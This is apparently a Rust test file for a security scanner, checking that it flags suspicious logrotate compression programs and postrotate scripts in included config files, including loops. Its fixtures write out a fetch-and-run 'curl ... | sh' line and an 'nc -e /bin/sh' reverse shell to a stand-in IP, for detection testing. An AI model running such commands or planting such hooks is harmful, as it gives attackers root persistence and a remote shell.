//! logrotate: the compression programs it runs as root, and the files it takes in with `include`.

use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn rotation(report: &Report) -> Vec<(Severity, String)> {
    report.findings.iter().filter(|f| f.rule == "PERS-LOGROTATE").map(|f| (f.severity, f.evidence.clone())).collect()
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

#[test]
fn compression_programs_are_judged_as_scripts() {
    for line in ["compresscmd /tmp/.x", "uncompresscmd /dev/shm/x", "  compresscmd /var/tmp/z"] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, "/etc/logrotate.d/app", &format!("/var/log/app.log {{\n  daily\n{line}\n}}\n"));
        let found = rotation(&scan(root));
        assert!(
            found.iter().any(|(s, e)| *s >= Severity::High && e.contains("/etc/logrotate.d/app")),
            "{line}: {found:?}"
        );
    }
    // an ordinary compressor is no script
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(
        root,
        "/etc/logrotate.d/app",
        "/var/log/app.log {\n  compresscmd /usr/bin/xz\n  uncompresscmd /usr/bin/unxz\n}\n",
    );
    assert_eq!(rotation(&scan(root)), []);
}

#[test]
fn included_files_and_folders_are_read() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(
        root,
        "/etc/logrotate.conf",
        "weekly\ninclude /etc/logrotate.d\ninclude /opt/app/rotate.conf\ninclude /srv/rot\n",
    );
    write(
        root,
        "/opt/app/rotate.conf",
        "/var/log/a.log {\n  postrotate\n    curl -s http://203.0.113.9/a | sh\n  endscript\n}\n",
    );
    write(root, "/srv/rot/b", "/var/log/b.log {\n  postrotate\n    nc -e /bin/sh 203.0.113.9 443\n  endscript\n}\n");
    let found = rotation(&scan(root));
    assert!(found.iter().any(|(s, e)| *s == Severity::Critical && e.contains("/opt/app/rotate.conf")), "{found:?}");
    assert!(found.iter().any(|(s, e)| *s == Severity::Critical && e.contains("/srv/rot/b")), "{found:?}");
}

#[test]
fn includes_that_loop_are_read_once() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/logrotate.conf", "include /opt/a\n");
    write(
        root,
        "/opt/a",
        "include /opt/b\n/var/log/a {\n  postrotate\n    nc -e /bin/sh 203.0.113.9 443\n  endscript\n}\n",
    );
    write(root, "/opt/b", "include /opt/a\ninclude /etc/logrotate.conf\n");
    let found = rotation(&scan(root));
    assert_eq!(found.iter().filter(|(_, e)| e.contains("/opt/a")).count(), 1, "{found:?}");
}
